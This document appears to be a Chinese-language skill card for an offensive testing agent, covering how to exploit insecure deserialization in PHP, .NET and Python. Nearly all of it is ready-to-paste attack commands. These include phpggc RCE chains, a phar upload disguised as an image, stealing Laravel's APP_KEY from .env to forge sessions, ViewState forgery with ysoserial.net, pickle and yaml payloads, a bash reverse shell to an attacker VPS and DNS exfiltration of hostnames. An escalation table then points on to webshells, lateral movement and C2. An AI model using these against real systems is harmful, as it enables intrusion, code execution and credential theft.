---
name: deserialization-other
aliases: ["phar文件能触发吗", "pickle接口怎么打", "PHP反序列化点在哪"]
description: >-
  不是 Java 的反序列化都来这张。触发：PHP 侧 `O:8:"stdClass"` / `a:2:{` 出现在 cookie 或参数、
  `__PHP_Incomplete_Class`、`Notice: unserialize(): Error at offset`、上传点存在（phar 触发）、
  Laravel 的 `APP_KEY` 泄露；.NET 页面有 `__VIEWSTATE`、`web.config` 泄露 `machineKey`；
  Python 的 `pickle`/`yaml.load` 接口与 Flask session cookie。
  产出：一条实测打通的链（phpggc 链名 / ViewState 伪造成功后渲染值 / pickle 回显）或 ViewState 的 MAC 结论。
  补充触发词：原型链、prototype pollution、__proto__、Node.js、lodash、merge 污染。
tags: [deserialization-other, 反序列化, 原型链, prototype-pollution]
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - php-deser-audit（unserialize 点定位、POP 链审计、phar 触发面）
  - aspnet-viewstate-hunt（ViewState 伪造、machineKey 来源、MAC 开关判定）
  - deserialization-methodology（pickle/dill/yaml、Flask session 签名）
version: 1.0.0
---

# 反序列化：PHP / .NET / Python

## 一、触发信号

- PHP：参数或 cookie 值形如 `O:8:"stdClass":0:{}`、`a:2:{s:4:"user";...}`、`TzoyOiJ4eCI6...`（base64）；报错 `__PHP_Incomplete_Class has no unserializer`、`Notice: unserialize(): Error at offset 0 of 12 bytes`、`Uncaught Error: Class "Xxx" not found`。
- PHP 存在上传点 + 任意文件操作（`file_exists`/`getimagesize`/`filemtime`/`unlink`）：`phar://` 反序列化的触发面。
- Laravel：`laravel_session` cookie（AES+HMAC，需 `APP_KEY`）；`.env` 泄露 → 直接签 payload。
- .NET：`__VIEWSTATE` + `__VIEWSTATEGENERATOR` + `__EVENTVALIDATION`；报错 `Validation of viewstate MAC failed`、`The state information is invalid for this page and might be corrupted`；`web.config` 可读 → `machineKey`。
- Python：`pickle.loads(base64.b64decode(...))` 接口、`yaml.load`（非 `safe_load`）、Flask `session` cookie（`eyJ...` 用 itsdangerous 签名）。
- 行为：改一个字符后页面 500 且带上述报错；同一参数传 `test` 与传序列化串响应不同。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | ① PHP：`system('id')` 回显 `uid=`，或 phar 触发后 `<COLLAB>` 收到来源是目标的 DNS/HTTP；② .NET：伪 ViewState 被接受（200）且页面渲染出我们塞的值（`whoami` 输出/自定义串），而无 `__VIEWSTATE` 时同样表单 500；③ Python：pickle payload 回显 `uid=`，或 `yaml.load` 触发反连成功 | 入口 + 链名/密钥 + 回显或 record |
| `unverified` | 只有 `__PHP_Incomplete_Class`（类不在 autoload 里）、`MAC validation failed`（key 不对）、`UnpicklingError`（到点了但格式/权限不对） | 记到点未打通 |
| `hint` | cookie 是 base64+HMAC 结构但解不开；页面有 `__VIEWSTATE` 但拿不到 machineKey；上传点存在但触发路径未知 | 只进台账 |
| `false-positive` | 自己在本机 `php -r` 跑通了 payload 就上报；ViewState 改一个字符仍 200 但页面本就无校验且内容无关；`*` 通配式返回来自业务模糊查询 | 记排除原因 |

ViewState 的门必须是双条件：**假 key 打上去 500（MAC failed）** + **真 key 打上去 200 且内容出现**。只满足一个都是 `unverified`。

## 三、可直接粘贴的命令

### 3.1 PHP：入口与 sink 确认

```bash
curl -s -i -m 15 '<TARGET>/index.php?data=test' | head -15
curl -s -m 15 --get --data-urlencode 'data=O:8:"stdClass":0:{}' '<TARGET>/index.php' -w '\n%{http_code}\n'
curl -s -m 15 --get --data-urlencode 'data=a:1:{s:1:"a";s:1:"b";}' '<TARGET>/index.php' -w '\n%{http_code} %{size_download}\n'
# cookie 型
curl -s -m 15 '<TARGET>/' -H 'Cookie: user=TzoyOiJzdGRDbGFzcyI6MDp7fQ==' -w '\n%{http_code}\n'
# 判框架与依赖（决定用哪条链）
curl -s '<TARGET>/composer.json'; curl -s '<TARGET>/composer.lock' | head -40
curl -s '<TARGET>/.env' | grep -E 'APP_KEY|APP_ENV'
```

### 3.2 phpggc 生成链（按框架挑，先 `-l` 看清单）

```bash
git clone --depth 1 https://github.com/ambionics/phpggc /opt/phpggc
php /opt/phpggc/phpggc -l | grep -i -E 'laravel|thinkphp|guzzle|monolog|swiftmailer|symfony|wordpress'
# 直接吃命令
php /opt/phpggc/phpggc Laravel/RCE9 system 'id' -b                 # base64，放进参数/cookie
php /opt/phpggc/phpggc ThinkPHP/RCE2 system 'id' -u                # urlencode
php /opt/phpggc/phpggc Monolog/RCE1 system 'id' -p phar -o /tmp/evil.phar
# 打进参数
curl -s -m 20 --get --data-urlencode "data=$(php /opt/phpggc/phpggc Laravel/RCE9 system 'id' -b)" '<TARGET>/index.php'
# 打进 cookie
curl -s -m 20 '<TARGET>/' -H "Cookie: payload=$(php /opt/phpggc/phpggc Laravel/RCE9 system 'id')"
# 只用回显拿不到时改带外
php /opt/phpggc/phpggc Laravel/RCE9 system 'nslookup $(hostname).<COLLAB>' -b
```

### 3.3 phar 反序列化（不需要 `unserialize` 点，只要一个文件操作）

```bash
php /opt/phpggc/phpggc Monolog/RCE1 system 'id' -p phar -o /tmp/evil.phar
cp /tmp/evil.phar /tmp/evil.jpg                      # 改名绕类型校验（phar 头仍在）
curl -s -m 30 -F 'file=@/tmp/evil.jpg;type=image/jpeg' '<TARGET>/api/upload'
# 拿到真实落盘路径后触发（任何 file_exists/getimagesize/filemtime 都算）
curl -s -m 20 --get --data-urlencode 'avatar=phar:///var/www/html/uploads/2024/evil.jpg/a' '<TARGET>/api/profile'
# 打包型（zip:// 也能触发）
php /opt/phpggc/phpggc Monolog/RCE1 system 'id' -p phar -o a.phar && zip -j payload.zip a.phar
curl -s -m 30 -F 'file=@payload.zip' '<TARGET>/api/import/zip'
curl -s -m 20 --get --data-urlencode 'p=phar:///var/www/html/uploads/payload.zip/a.phar/a' '<TARGET>/api/preview'
```

判据：`phar://` 路径**必须真实存在**（先上传成功并确认路径）；路径不存在时 `file_exists` 返回 false，链不执行。

### 3.4 Laravel APP_KEY 路线

```bash
curl -s '<TARGET>/.env' | grep APP_KEY
# 用 key 解现有 session（拿到管理员身份）或签一个 RCE payload
php -r 'echo file_get_contents("/opt/laravel-crypto-killer/laravel_cookie.php");'
python3 laravel_cookie.py --key "$(grep APP_KEY <(curl -s '<TARGET>/.env') | cut -d= -f2-)" \
  --payload "$(php /opt/phpggc/phpggc Laravel/RCE9 system 'id')"
curl -s -m 20 '<TARGET>/' -H 'Cookie: laravel_session=<生成值>' -w '\n%{http_code}\n'
```

### 3.5 .NET ViewState 伪造

```bash
# ① 取原始 ViewState 与 generator
curl -s -m 15 '<TARGET>/Default.aspx' -o /tmp/vs.html
VS=$(grep -o 'id="__VIEWSTATE" value="[^"]*"' /tmp/vs.html | sed 's/.*value="//;s/"$//')
GEN=$(grep -o 'id="__VIEWSTATEGENERATOR" value="[^"]*"' /tmp/vs.html | sed 's/.*value="//;s/"$//')
echo "GEN=$GEN len=${#VS}"
# ② 判 MAC 开关：破坏尾部 4 字节
curl -s -m 15 '<TARGET>/Default.aspx' --data-urlencode "__VIEWSTATE=${VS:0:${#VS}-4}AAAA" -w '\n%{http_code}\n'
#    200 正常渲染 → 未开 MAC，可直接伪造（LosFormatter/ObjectStateFormatter）
#    500 且 "Validation of viewstate MAC failed" → 需要 machineKey
# ③ machineKey 来源：配置泄露 / 目录穿越 / 备份文件 / 已知默认值 / padding oracle
curl -s '<TARGET>/web.config' -o /tmp/web.config; grep -i -A2 machineKey /tmp/web.config
# ④ 生成（ysoserial.net）——参数按 ②③ 的结果填
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "whoami" --validationalg="SHA1" --validationkey="<VALIDATIONKEY>" --generator="$GEN" --viewstateuserkey="<USERKEY>" --islegacy --path="/Default.aspx" --apppath="/" -o base64
# ⑤ 打上去
curl -s -m 20 '<TARGET>/Default.aspx' --data-urlencode "__VIEWSTATE=<GENERATED>" -w '\n%{http_code}\n'
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" --path="/Default.aspx" --apppath="/" --isdebug -o base64   # 无 generator 的畸形表单
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "cmd /c whoami" -o base64                                            # 其它 formatter
ysoserial.exe -f ObjectStateFormatter -g TypeConfuseDelegate -c "cmd /c whoami" -o base64
```

### 3.6 Python pickle / yaml.load

```bash
# pickle：一条命令生成 base64（回显版 / 带外版）
python3 -c "import pickle,os,base64;print(base64.b64encode(pickle.dumps(type('E',(),{'__reduce__':lambda s:(os.system,('id',))})())).decode())"
python3 -c "import pickle,os,base64;print(base64.b64encode(pickle.dumps(type('E',(),{'__reduce__':lambda s:(os.system,('nslookup \$(hostname).<COLLAB>',))})())).decode())"
curl -s -m 20 --get --data-urlencode "data=$(python3 -c \"import pickle,os,base64;print(base64.b64encode(pickle.dumps(type('E',(),{'__reduce__':lambda s:(os.system,('id',))})())).decode())\")" '<TARGET>/api/load' -w '\n%{http_code}\n'
# yaml.load（非 safe_load）
cat > /tmp/x.yml <<'YML'
!!python/object/apply:os.system ["id"]
YML
curl -s -m 20 -X POST '<TARGET>/api/ci/parse' -H 'Content-Type: application/x-yaml' --data-binary @/tmp/x.yml
cat > /tmp/y2.yml <<'YML'
!!python/object/apply:subprocess.Popen
- [bash, -c, "bash -i >& /dev/tcp/<VPS>/9001 0>&1"]
YML
# Flask session（itsdangerous）
flask-unsign --decode --cookie '<SESSION_COOKIE>'
flask-unsign --unsign --cookie '<SESSION_COOKIE>' --wordlist /usr/share/wordlists/rockyou.txt
flask-unsign --sign --cookie "{'admin': True, 'user_id': 1}" --secret '<SECRET_KEY>'
```

### 3.7 工具与收口

```bash
python3 php_unserialize_scanner.py -u '<TARGET>/index.php' --param data      # PHP 多框架自动试链
php /opt/phpggc/phpggc -l | wc -l                                            # 本地链总数（确认工具装好）
```

### 补充：hunt-aspnet 的可执行细节

> 源卡 `hermes-skills/security/hunt-aspnet/SKILL.md`（22879 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Payload & Detection Patterns**

```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.example/page.aspx" \
  --data "__VIEWSTATE=AAAA&__VIEWSTATEGENERATOR=AAAA"
# Inspect body for:
#  - "Validation of viewstate MAC failed" → confirms signed ViewState
#  - "The state information is invalid for this page" → confirms ALTERNATE parser path
#  - "Version Information: Microsoft .NET Framework Version:X.X.XXXXX" → exact patch level
#  - "Microsoft.SharePoint.Client.ServerStub..." → SharePoint farm
```

**Attack Surface Signals**

```bash
X-AspNet-Version: 4.0.30319          (classic — disclosure on its own)
X-Powered-By: ASP.NET
X-AspNetMvc-Version: 5.2
Server: Microsoft-IIS/10.0
Set-Cookie: ASP.NET_SessionId=...
Set-Cookie: .ASPXAUTH=...            (Forms auth cookie)
Set-Cookie: .ASPXFORMSAUTH=...
Set-Cookie: ASP.NET_SessionId=...; SameSite=None  (suggests cross-origin embedding)
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| PHP RCE | 冰蝎/哥斯拉马、反连 | `webshell-toolkit`、`shell-handler` |
| machineKey | 全站 ViewState 伪造 + 打同集群其它 .NET | `internal` 角色、`lateral-movement` |
| `APP_KEY` | 解现有 session 拿管理员、伪造任意用户 | `authz/admin-panel-postauth` |
| phar 触发点 | 找更多文件操作 sink 扩大 | 本卡 §3.3 |
| pickle RCE | 反连 + 通道 | `tunnel-c2` |
| 只有 MAC 报错 | 找 `machineKey` 的泄露路径 | `host-post-exploit`（配置搜集） |

## 五、常见假阴性

1. **本机能跑通就上报**：phpggc 的链依赖目标类存在；线上报 `__PHP_Incomplete_Class` 就是类不在 autoload 里，得先探版本（`composer.lock` 泄露、报错栈、`/vendor/`).
2. **ViewState 只改一字符就判"有 MAC"**：有的站点异常回 200 空页；判据是报错文案 `Validation of viewstate MAC failed`，并同时改 `__EVENTVALIDATION`。
3. **phar 不触发就判死**：`phar://` 路径必须真实存在且被**服务端**解析（不是我们的 curl）；确认上传后的真实路径（回显/下载链接/目录猜测）。
4. **pickle 被 `safe` 加载器/JSON 拦就放弃**：先看报错类型；`insecure deserialization` 常藏在文件上传解析、缓存、队列消费里，不在 HTTP 参数上。
5. **yaml 用 `safe_load` / 无 MAC 的 ViewState 打不动就放弃**：前者换 `ruamel.yaml` 旧接口或 CI 的其它解析器；后者是 `LosFormatter`，用 `-p ObjectStateFormatter` 或手搓 base64 的 `ObjectStateFormatter` 数据。
6. **只测一个框架**：ThinkPHP 站也可能有 Laravel 依赖包；`phpggc -l` 全量试 3~5 条常见链（Laravel/Monolog/Guzzle/ThinkPHP/Symfony）。

## 六、清理与留痕

- 删上传的 phar/图片/zip 与导入失败的临时文件；`rm -f /tmp/evil.* /tmp/p*.b64 /tmp/x.yml /tmp/y2.yml`。
- 停本地服务：`pkill -f 'http.server|marshalsec'`；`flask-unsign` 为离线工具无需清理。
- 目标侧若落了 webshell/临时文件，删除并验证（重新请求 404）。
- 留痕 `runs/<ts>-deser-other-<host>.md`：框架与版本、链名、生成命令原文、`phar://` 完整路径、ViewState 的 generator 与 validationkey 来源、`__VIEWSTATEGENERATOR` 值、回显或 record。

## 七、与相邻卡的分工

Java（Shiro/Fastjson/T3/JNDI）归 `deserialization-java`；表达式注入（SpEL/OGNL/EL）归 `expression-language`；模板引擎归 `ssti`；上传点本身的类型绕过与落马归 `upload-to-execution-lastmile`；PHP 源码里找 `unserialize` sink 的审计动作已并入本卡 `absorbed`，只判有没有洞归 `vuln-scan`。
